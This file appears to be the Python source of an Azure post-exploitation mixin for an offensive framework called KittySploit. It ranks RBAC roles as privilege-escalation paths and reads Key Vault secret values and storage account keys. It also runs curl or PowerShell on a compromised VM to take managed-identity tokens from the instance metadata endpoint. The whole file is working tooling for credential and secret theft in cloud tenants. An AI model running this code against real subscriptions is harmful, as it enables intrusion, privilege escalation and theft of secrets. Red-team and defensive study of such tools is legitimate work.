#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Shared helpers for Azure Run Command post-exploitation modules.

This mixin is mixed into post modules that operate on KittySploit sessions
created via Azure ``Run Command``. Session metadata (subscription, resource
group, VM name, OS type) is read from ``framework.session_manager``; Azure
Management API calls use ``DefaultAzureCredential`` (CLI, env, managed identity).

Requires optional packages: ``azure-identity``, ``azure-mgmt-resource``,
``azure-mgmt-subscription``. Call :meth:`AzurePostMixin._azure_require_sdk`
before any SDK use.
"""

from __future__ import annotations

from typing import Any, Dict, List, Optional, TYPE_CHECKING

from lib.protocols.oauth.entra_token import EntraTokenMixin

if TYPE_CHECKING:
    from azure.identity import DefaultAzureCredential as DefaultAzureCredentialType

try:
    from azure.identity import DefaultAzureCredential
    from azure.mgmt.resource import ResourceManagementClient
    from azure.mgmt.subscription import SubscriptionClient

    AZURE_AVAILABLE = True
except Exception:
    DefaultAzureCredential = ResourceManagementClient = SubscriptionClient = None  # type: ignore[misc, assignment]
    AZURE_AVAILABLE = False


def _azure_url_quote(value: str) -> str:
    from urllib.parse import quote

    return quote(value, safe="")


class AzureRbacAnalyzer:
    """Heuristic Azure RBAC privesc mapping — subclass to extend role GUID rules."""

    ROLE_OWNER = "/providers/Microsoft.Authorization/roleDefinitions/8e3af657-a8ff-443c-a75c-2fe8c4bcb635"
    ROLE_USER_ACCESS_ADMIN = (
        "/providers/Microsoft.Authorization/roleDefinitions/18d7d88d-d35e-4fb5-a5c3-7773c20a72d9"
    )
    ROLE_CONTRIBUTOR = (
        "/providers/Microsoft.Authorization/roleDefinitions/b24988ac-6180-42a0-ab88-20f7382dd24c"
    )
    ROLE_KV_SECRETS_OFFICER = (
        "/providers/Microsoft.Authorization/roleDefinitions/b86a8fe4-44ce-4948-aee5-eccb2c155cd7"
    )

    # Actions that commonly enable subscription takeover (substring match on permission actions)
    PRIVESC_ACTION_RULES: tuple[tuple[str, str, str, str], ...] = (
        (
            "Microsoft.Authorization/roleAssignments/write",
            "azure_role_assignment_write",
            "CRITICAL",
            "Can assign RBAC roles (including Owner) to self or allies.",
        ),
        (
            "Microsoft.Authorization/roleDefinitions/write",
            "azure_custom_role_write",
            "HIGH",
            "Can create or update custom role definitions with dangerous actions.",
        ),
        (
            "Microsoft.Storage/storageAccounts/listKeys/action",
            "azure_storage_list_keys",
            "HIGH",
            "Can retrieve storage account keys (full data-plane access).",
        ),
        (
            "Microsoft.ContainerService/managedClusters/listClusterAdminCredential/action",
            "azure_aks_admin_credential",
            "CRITICAL",
            "Can obtain AKS cluster-admin kubeconfig.",
        ),
    )

    def role_privesc_paths(
        self,
        assignments: List[Dict[str, Any]],
        principal_id: str = "",
        role_definitions: Optional[Dict[str, Dict[str, Any]]] = None,
    ) -> List[Dict[str, str]]:
        paths: List[Dict[str, str]] = []
        pid = (principal_id or "").strip().lower()
        rules = (
            (self.ROLE_OWNER, "azure_owner", "CRITICAL", "Full control of subscription resources and RBAC."),
            (
                self.ROLE_USER_ACCESS_ADMIN,
                "azure_user_access_administrator",
                "CRITICAL",
                "Can grant any role including Owner to self or allies.",
            ),
            (
                self.ROLE_CONTRIBUTOR,
                "azure_contributor",
                "HIGH",
                "Manage almost all resources; pivot via VM extensions / run command.",
            ),
            (
                self.ROLE_KV_SECRETS_OFFICER,
                "azure_key_vault_secrets_officer",
                "HIGH",
                "Read/write Key Vault secrets — common lateral movement.",
            ),
        )
        assigned_role_ids: List[str] = []
        for row in assignments or []:
            rid = str(row.get("role_definition_id") or "")
            if pid and str(row.get("principal_id") or "").lower() != pid:
                continue
            assigned_role_ids.append(rid)
            for role_guid, path_id, severity, impact in rules:
                if role_guid in rid:
                    paths.append({"id": path_id, "severity": severity, "impact": impact})

        role_defs = role_definitions or {}
        for rid in assigned_role_ids:
            short = rid.rsplit("/", 1)[-1].lower()
            definition = role_defs.get(rid) or role_defs.get(short) or {}
            props = definition.get("properties") or definition
            role_name = str(props.get("roleName") or props.get("role_name") or short)
            role_type = str(props.get("type") or "")
            perms = props.get("permissions") or []
            actions: List[str] = []
            for block in perms:
                if not isinstance(block, dict):
                    continue
                actions.extend(block.get("actions") or [])
                actions.extend(block.get("dataActions") or [])
            if role_type.lower() == "customrole":
                paths.append(
                    {
                        "id": f"azure_custom_role:{role_name}",
                        "severity": "MEDIUM",
                        "impact": f"Assigned custom role {role_name!r} — review permissions.",
                    }
                )
            for action in actions:
                action_low = action.lower()
                for needle, path_id, severity, impact in self.PRIVESC_ACTION_RULES:
                    if needle.lower() in action_low or (
                        needle.endswith("*") and action_low.startswith(needle[:-1].lower())
                    ):
                        paths.append(
                            {
                                "id": path_id,
                                "severity": severity,
                                "impact": f"{impact} (role {role_name})",
                            }
                        )
        dedup = {p["id"]: p for p in paths}
        return list(dedup.values())


class AzureArmClient(AzureRbacAnalyzer):
    """ARM / data-plane REST helpers — subclass to add resource-specific clients."""

    def arm_request(
        self,
        method: str,
        url: str,
        *,
        body: Optional[dict] = None,
        token_scope: str = "https://management.azure.com/.default",
        timeout: int = 45,
    ) -> Dict[str, Any]:
        import json
        import urllib.error
        import urllib.request

        credential = self._azure_credential()
        token = credential.get_token(token_scope)
        bearer = getattr(token, "token", "") or ""
        data = None
        headers = {"Authorization": f"Bearer {bearer}", "Accept": "application/json"}
        if body is not None:
            data = json.dumps(body).encode("utf-8")
            headers["Content-Type"] = "application/json"
        req = urllib.request.Request(url, data=data, headers=headers, method=method.upper())
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                raw = resp.read().decode("utf-8", errors="replace")
                if not raw.strip():
                    return {"ok": True, "status": resp.status, "body": {}}
                return {"ok": True, "status": resp.status, "body": json.loads(raw)}
        except urllib.error.HTTPError as exc:
            err_body = exc.read().decode("utf-8", errors="replace") if exc.fp else ""
            return {"ok": False, "status": exc.code, "error": err_body[:800]}
        except Exception as exc:
            return {"ok": False, "status": 0, "error": str(exc)}

    def list_resources_by_type(
        self,
        resource_type: str,
        *,
        resource_group: str = "",
        max_items: int = 100,
    ) -> List[Dict[str, Any]]:
        subscription_id = self._azure_subscription_id()
        if not subscription_id:
            return []
        filt = f"resourceType eq '{resource_type}'"
        if resource_group:
            base = (
                f"https://management.azure.com/subscriptions/{subscription_id}"
                f"/resourceGroups/{resource_group}/resources"
            )
        else:
            base = f"https://management.azure.com/subscriptions/{subscription_id}/resources"
        url = f"{base}?api-version=2021-04-01&$filter={_azure_url_quote(filt)}"
        result = self.arm_request("GET", url)
        if not result.get("ok"):
            return []
        rows: List[Dict[str, Any]] = []
        for item in (result.get("body") or {}).get("value") or []:
            rows.append(
                {
                    "name": item.get("name", ""),
                    "type": item.get("type", ""),
                    "location": item.get("location", ""),
                    "id": item.get("id", ""),
                    "resource_group": (
                        str(item.get("id") or "").split("/")[4]
                        if item.get("id")
                        else resource_group
                    ),
                }
            )
            if len(rows) >= max(1, int(max_items or 100)):
                break
        return rows

    def list_role_definitions(self, *, max_items: int = 250) -> Dict[str, Dict[str, Any]]:
        subscription_id = self._azure_subscription_id()
        if not subscription_id:
            return {}
        url = (
            f"https://management.azure.com/subscriptions/{subscription_id}"
            f"/providers/Microsoft.Authorization/roleDefinitions"
            f"?api-version=2022-04-01&$top={max(1, int(max_items or 250))}"
        )
        result = self.arm_request("GET", url)
        if not result.get("ok"):
            return {}
        by_id: Dict[str, Dict[str, Any]] = {}
        for item in (result.get("body") or {}).get("value") or []:
            rid = str(item.get("id") or "")
            by_id[rid] = item
            if rid:
                by_id[rid.rsplit("/", 1)[-1].lower()] = item
        return by_id

    def key_vault_uri(self, resource_id: str) -> str:
        resource_id = (resource_id or "").strip()
        if not resource_id:
            return ""
        url = f"https://management.azure.com{resource_id}?api-version=2023-02-01"
        result = self.arm_request("GET", url)
        if not result.get("ok"):
            return ""
        props = (result.get("body") or {}).get("properties") or {}
        return str(props.get("vaultUri") or "").rstrip("/")

    def list_key_vaults(self, *, max_items: int = 50) -> List[Dict[str, Any]]:
        vaults = self.list_resources_by_type("Microsoft.KeyVault/vaults", max_items=max_items)
        for vault in vaults:
            rid = vault.get("id") or ""
            if rid:
                vault["vault_uri"] = self.key_vault_uri(rid)
        return vaults

    def list_key_vault_secret_names(
        self, vault_name: str, vault_uri: str, *, max_items: int = 50
    ) -> List[Dict[str, str]]:
        vault_uri = (vault_uri or "").rstrip("/")
        if not vault_uri:
            vault_uri = f"https://{vault_name}.vault.azure.net"
        url = f"{vault_uri}/secrets?api-version=7.4&maxresults={max(1, min(max_items, 25))}"
        result = self.arm_request("GET", url, token_scope="https://vault.azure.net/.default")
        if not result.get("ok"):
            return []
        rows: List[Dict[str, str]] = []
        for item in (result.get("body") or {}).get("value") or []:
            rows.append(
                {
                    "id": str(item.get("id") or ""),
                    "name": str((item.get("id") or "").rsplit("/", 1)[-1]),
                    "enabled": str((item.get("attributes") or {}).get("enabled")),
                }
            )
        return rows

    def get_key_vault_secret_value(self, secret_id: str) -> str:
        secret_id = (secret_id or "").rstrip("/")
        if not secret_id:
            return ""
        if not secret_id.startswith("https://"):
            return ""
        url = f"{secret_id}?api-version=7.4"
        result = self.arm_request("GET", url, token_scope="https://vault.azure.net/.default")
        if not result.get("ok"):
            return ""
        return str((result.get("body") or {}).get("value") or "")

    def list_storage_accounts(self, *, max_items: int = 40) -> List[Dict[str, Any]]:
        return self.list_resources_by_type("Microsoft.Storage/storageAccounts", max_items=max_items)

    def list_storage_account_keys(self, resource_id: str) -> List[Dict[str, str]]:
        resource_id = (resource_id or "").strip().rstrip("/")
        if not resource_id:
            return []
        url = f"https://management.azure.com{resource_id}/listKeys?api-version=2023-01-01"
        result = self.arm_request("POST", url, body={})
        if not result.get("ok"):
            return []
        keys: List[Dict[str, str]] = []
        for item in (result.get("body") or {}).get("keys") or []:
            keys.append(
                {
                    "key_name": str(item.get("keyName") or ""),
                    "permissions": str(item.get("permissions") or ""),
                    "value": str(item.get("value") or ""),
                }
            )
        return keys

    def list_aks_clusters(self, *, max_items: int = 30) -> List[Dict[str, Any]]:
        rows = self.list_resources_by_type(
            "Microsoft.ContainerService/managedClusters", max_items=max_items
        )
        enriched: List[Dict[str, Any]] = []
        for row in rows:
            rid = row.get("id") or ""
            if not rid:
                enriched.append(row)
                continue
            url = f"https://management.azure.com{rid}?api-version=2024-01-01"
            detail = self.arm_request("GET", url)
            props = (detail.get("body") or {}).get("properties") or {}
            row["properties"] = {
                "kubernetesVersion": props.get("kubernetesVersion"),
                "enableRBAC": props.get("enableRBAC"),
                "disableLocalAccounts": props.get("disableLocalAccounts"),
                "apiServerAccessProfile": props.get("apiServerAccessProfile"),
                "identityProfile": props.get("identityProfile"),
                "aadProfile": props.get("aadProfile"),
                "fqdn": props.get("fqdn"),
                "privateFQDN": props.get("privateFQDN"),
            }
            enriched.append(row)
        return enriched


class AzurePostMixin(EntraTokenMixin, AzureArmClient):
    """Mixin providing Azure SDK helpers for ``azure_run_command`` sessions.

    Inherits JWT claim decoding from :class:`EntraTokenMixin`. Post modules
    should set ``session_id`` (option object or string) before calling these
    helpers.
    """

    def _azure_require_sdk(self) -> None:
        """Ensure Azure management SDK wheels are importable.

        Raises:
            RuntimeError: If ``azure-identity`` or management clients are not installed.
        """
        if not AZURE_AVAILABLE:
            raise RuntimeError(
                "Azure SDK packages are missing. Install azure-identity, "
                "azure-mgmt-resource, and azure-mgmt-subscription."
            )

    def _session_id_value(self) -> str:
        """Return the active module session id as a plain string.

        Supports both raw strings and option objects with a ``.value`` attribute.

        Returns:
            Trimmed session id, or empty string when unset.
        """
        if not hasattr(self, "session_id"):
            return ""
        session_id_attr = getattr(self, "session_id")
        if hasattr(session_id_attr, "value"):
            return str(session_id_attr.value or "").strip()
        return str(session_id_attr or "").strip()

    def _azure_session_data(self) -> Dict[str, Any]:
        """Load session ``data`` dict for the current Azure Run Command session.

        Returns:
            Copy of session metadata (subscription, RG, VM, etc.), or ``{}`` if the
            session is missing or has no data.
        """
        session_id_value = self._session_id_value()
        if not session_id_value or not self.framework:
            return {}
        session = self.framework.session_manager.get_session(session_id_value)
        if not session or not session.data:
            return {}
        return dict(session.data)

    def _azure_subscription_id(self) -> str:
        """Return Azure subscription id stored on the session.

        Returns:
            Subscription GUID string, or empty if not set.
        """
        return str(self._azure_session_data().get("subscription_id") or "").strip()

    def _azure_resource_group(self) -> str:
        """Return resource group name from session metadata.

        Returns:
            Resource group name, or empty if not set.
        """
        return str(self._azure_session_data().get("resource_group") or "").strip()

    def _azure_vm_name(self) -> str:
        """Return target VM name from session metadata.

        Returns:
            Virtual machine name, or empty if not set.
        """
        return str(self._azure_session_data().get("vm_name") or "").strip()

    def _azure_os_type(self) -> str:
        """Return guest OS family for the session (``linux`` or ``windows``).

        Returns:
            Lowercase OS type; defaults to ``linux`` when absent.
        """
        return str(self._azure_session_data().get("os_type") or "linux").strip().lower()

    def _azure_credential(self) -> "DefaultAzureCredentialType":
        """Build an Azure ``DefaultAzureCredential`` chain.

        Returns:
            Configured credential instance for Management API calls.

        Raises:
            RuntimeError: If the Azure SDK is not installed.
        """
        self._azure_require_sdk()
        return DefaultAzureCredential()

    def _azure_whoami(self) -> Dict[str, Any]:
        """Resolve caller identity and subscription context for the active session.

        Obtains an ARM token, decodes JWT claims, and optionally enriches with
        subscription display name and state from the Subscription API.

        Returns:
            Dict with keys such as ``subscription_id``, ``resource_group``,
            ``vm_name``, ``tenant_id``, ``object_id``, ``upn``, and
            ``subscription_name`` when lookup succeeds.

        Raises:
            RuntimeError: If the Azure SDK is not installed.
        """
        self._azure_require_sdk()
        credential = self._azure_credential()
        token = credential.get_token("https://management.azure.com/.default")
        claims = self.entra_decode_jwt_claims(getattr(token, "token", "") or "")

        identity = {
            "subscription_id": self._azure_subscription_id(),
            "resource_group": self._azure_resource_group(),
            "vm_name": self._azure_vm_name(),
            "os_type": self._azure_os_type(),
            "tenant_id": claims.get("tid", ""),
            "object_id": claims.get("oid", ""),
            "app_id": claims.get("appid", ""),
            "upn": claims.get("upn", ""),
            "name": claims.get("name", ""),
            "unique_name": claims.get("unique_name", ""),
        }

        subscription_id = identity["subscription_id"]
        if subscription_id:
            try:
                sub_client = SubscriptionClient(credential)
                sub = sub_client.subscriptions.get(subscription_id)
                identity["subscription_name"] = getattr(sub, "display_name", "") or ""
                identity["subscription_state"] = str(getattr(sub, "state", "") or "")
            except Exception:
                pass

        return identity

    def _azure_list_resources(
        self,
        *,
        resource_group: str = "",
        filter_expr: str = "",
        max_items: int = 200,
    ) -> List[Dict[str, Any]]:
        """List ARM resources in the session subscription (optionally scoped to RG).

        Args:
            resource_group: When set, only list resources in this resource group.
            filter_expr: Optional OData filter passed to the Azure SDK (e.g. type eq '...').
            max_items: Maximum number of resources to return (default 200).

        Returns:
            List of dicts with ``name``, ``type``, ``location``, ``resource_group``, ``id``.

        Raises:
            RuntimeError: If the Azure SDK is not installed.
        """
        self._azure_require_sdk()
        subscription_id = self._azure_subscription_id()
        if not subscription_id:
            return []

        credential = self._azure_credential()
        client = ResourceManagementClient(credential, subscription_id)
        resources: List[Dict[str, Any]] = []
        limit = max(1, int(max_items or 200))

        if resource_group:
            iterator = client.resources.list_by_resource_group(
                resource_group,
                filter=filter_expr or None,
            )
        else:
            iterator = client.resources.list(filter=filter_expr or None)

        for item in iterator:
            resources.append(
                {
                    "name": getattr(item, "name", ""),
                    "type": getattr(item, "type", ""),
                    "location": getattr(item, "location", ""),
                    "resource_group": (
                        str(getattr(item, "id", "") or "").split("/")[4]
                        if getattr(item, "id", None)
                        else resource_group
                    ),
                    "id": getattr(item, "id", ""),
                }
            )
            if len(resources) >= limit:
                break
        return resources

    def _azure_arm_token(self) -> str:
        """Return a management.azure.com bearer token."""
        self._azure_require_sdk()
        credential = self._azure_credential()
        token = credential.get_token("https://management.azure.com/.default")
        return getattr(token, "token", "") or ""

    def _azure_list_role_assignments(self, *, max_items: int = 200) -> List[Dict[str, Any]]:
        """List RBAC role assignments at subscription scope for the current identity context."""
        import json
        import urllib.error
        import urllib.request

        subscription_id = self._azure_subscription_id()
        if not subscription_id:
            return []

        token = self._azure_arm_token()
        if not token:
            return []

        url = (
            f"https://management.azure.com/subscriptions/{subscription_id}"
            f"/providers/Microsoft.Authorization/roleAssignments"
            f"?api-version=2022-04-01&$top={max(1, int(max_items or 200))}"
        )
        req = urllib.request.Request(
            url,
            headers={"Authorization": f"Bearer {token}", "Accept": "application/json"},
        )
        try:
            with urllib.request.urlopen(req, timeout=30) as resp:
                payload = json.loads(resp.read().decode("utf-8", errors="replace"))
        except urllib.error.HTTPError as exc:
            body = exc.read().decode("utf-8", errors="replace") if exc.fp else ""
            raise RuntimeError(f"ARM roleAssignments failed ({exc.code}): {body[:300]}") from exc
        except Exception as exc:
            raise RuntimeError(f"ARM roleAssignments failed: {exc}") from exc

        rows: List[Dict[str, Any]] = []
        for item in payload.get("value") or []:
            props = item.get("properties") or {}
            rows.append(
                {
                    "name": item.get("name", ""),
                    "scope": props.get("scope", ""),
                    "principal_id": props.get("principalId", ""),
                    "principal_type": props.get("principalType", ""),
                    "role_definition_id": props.get("roleDefinitionId", ""),
                }
            )
        return rows[: max(1, int(max_items or 200))]

    def _azure_role_privesc_hints(
        self,
        assignments: List[Dict[str, Any]],
        principal_id: str = "",
        *,
        include_custom_roles: bool = True,
    ) -> List[Dict[str, str]]:
        role_defs: Dict[str, Dict[str, Any]] = {}
        if include_custom_roles:
            try:
                role_defs = self.list_role_definitions()
            except Exception:
                role_defs = {}
        return self.role_privesc_paths(assignments, principal_id, role_defs)

    def _azure_imds_token_from_vm(
        self,
        resource: str = "https://management.azure.com/",
        *,
        api_version: str = "2018-02-01",
    ) -> Dict[str, Any]:
        """Query Azure Instance Metadata Service from the guest VM via Run Command."""
        resource = (resource or "https://management.azure.com/").strip()
        os_type = self._azure_os_type()
        if os_type == "windows":
            ps = (
                "$r = Invoke-RestMethod -Headers @{Metadata='true'} -Uri "
                f"'http://169.254.169.254/metadata/identity/oauth2/token"
                f"?api-version={api_version}&resource={resource}' -UseBasicParsing; "
                "$r | ConvertTo-Json -Compress"
            )
            raw = (self.cmd_execute(ps) or "").strip()
        else:
            cmd = (
                "curl -s -H Metadata:true "
                f"'http://169.254.169.254/metadata/identity/oauth2/token"
                f"?api-version={api_version}&resource={resource}'"
            )
            raw = (self.cmd_execute(cmd) or "").strip()
        if not raw:
            return {"ok": False, "error": "empty IMDS response"}
        try:
            import json

            payload = json.loads(raw)
            return {
                "ok": bool(payload.get("access_token")),
                "access_token": payload.get("access_token", ""),
                "expires_in": payload.get("expires_in"),
                "client_id": payload.get("client_id"),
                "resource": resource,
            }
        except Exception:
            return {"ok": False, "error": "failed to parse IMDS JSON", "raw": raw[:500]}